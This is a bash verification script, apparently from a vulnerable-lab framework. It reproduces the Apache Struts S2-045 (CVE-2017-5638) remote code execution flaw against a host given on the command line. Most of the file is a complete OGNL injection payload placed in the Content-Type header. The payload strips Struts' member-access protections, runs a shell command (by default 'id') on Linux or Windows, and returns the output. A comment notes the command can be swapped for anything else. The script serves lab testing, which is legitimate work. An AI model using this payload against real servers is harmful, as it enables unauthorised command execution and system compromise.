#!/usr/bin/env bash
#
# Ground-truth verification for the struts2_s2_045 native vuln role.
#
# CONVENTION (every deploy_native role ships one of these):
#   Usage:  verify.sh <target_host> [port] [path]
#   Runs the role's ground-truth exploit against a deployed target and greps the
#   response for the vuln's success signal.
#   Exit 0 = exploit reproduced (PASS)   ·   Exit 1 = signal not found (FAIL)
#   Prints one PASS/FAIL summary line (parseable) + evidence.
#
# This vuln: Apache Struts 2.3.30 S2-045 (CVE-2017-5638) — RCE via an OGNL expression in the
# Jakarta multipart Content-Type header. Signal: `uid=` (from `id`).
#
# The native role deploys the showcase as a WAR, so the default path is /struts2-showcase/
# showcase.action. Vulhub's reference image serves the showcase at context / (use `/index.action`).
set -uo pipefail

ROLE="struts2_s2_045"
HOST="${1:?usage: verify.sh <target_host> [port] [path]}"
PORT="${2:-8080}"
PATH_="${3:-/struts2-showcase/showcase.action}"
SIGNAL='uid='

# OGNL in the Content-Type header: clear member-access restrictions, run `id`, copy output to
# the response. `#cmd="id"` is the command; change it to run something else.
PAYLOAD='%{(#nike="multipart/form-data").(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context["com.opensymphony.xwork2.ActionContext.container"]).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd="id").(#iswin=(@java.lang.System@getProperty("os.name").toLowerCase().contains("win"))).(#cmds=(#iswin?{"cmd.exe","/c",#cmd}:{"/bin/bash","-c",#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}'

URL="http://${HOST}:${PORT}${PATH_}"
OUT="$(curl -s --max-time 25 "$URL" -H "Content-Type: ${PAYLOAD}" 2>/dev/null)"

if grep -q "$SIGNAL" <<<"$OUT"; then
  echo "PASS  ${ROLE}  ${HOST}:${PORT}  (signal: ${SIGNAL})"
  grep -o 'uid=[^ <]*' <<<"$OUT" | head -1
  exit 0
else
  echo "FAIL  ${ROLE}  ${HOST}:${PORT}  (signal '${SIGNAL}' not found)"
  echo "---- response (first 300 chars) ----"
  printf '%s\n' "${OUT:0:300}"
  exit 1
fi
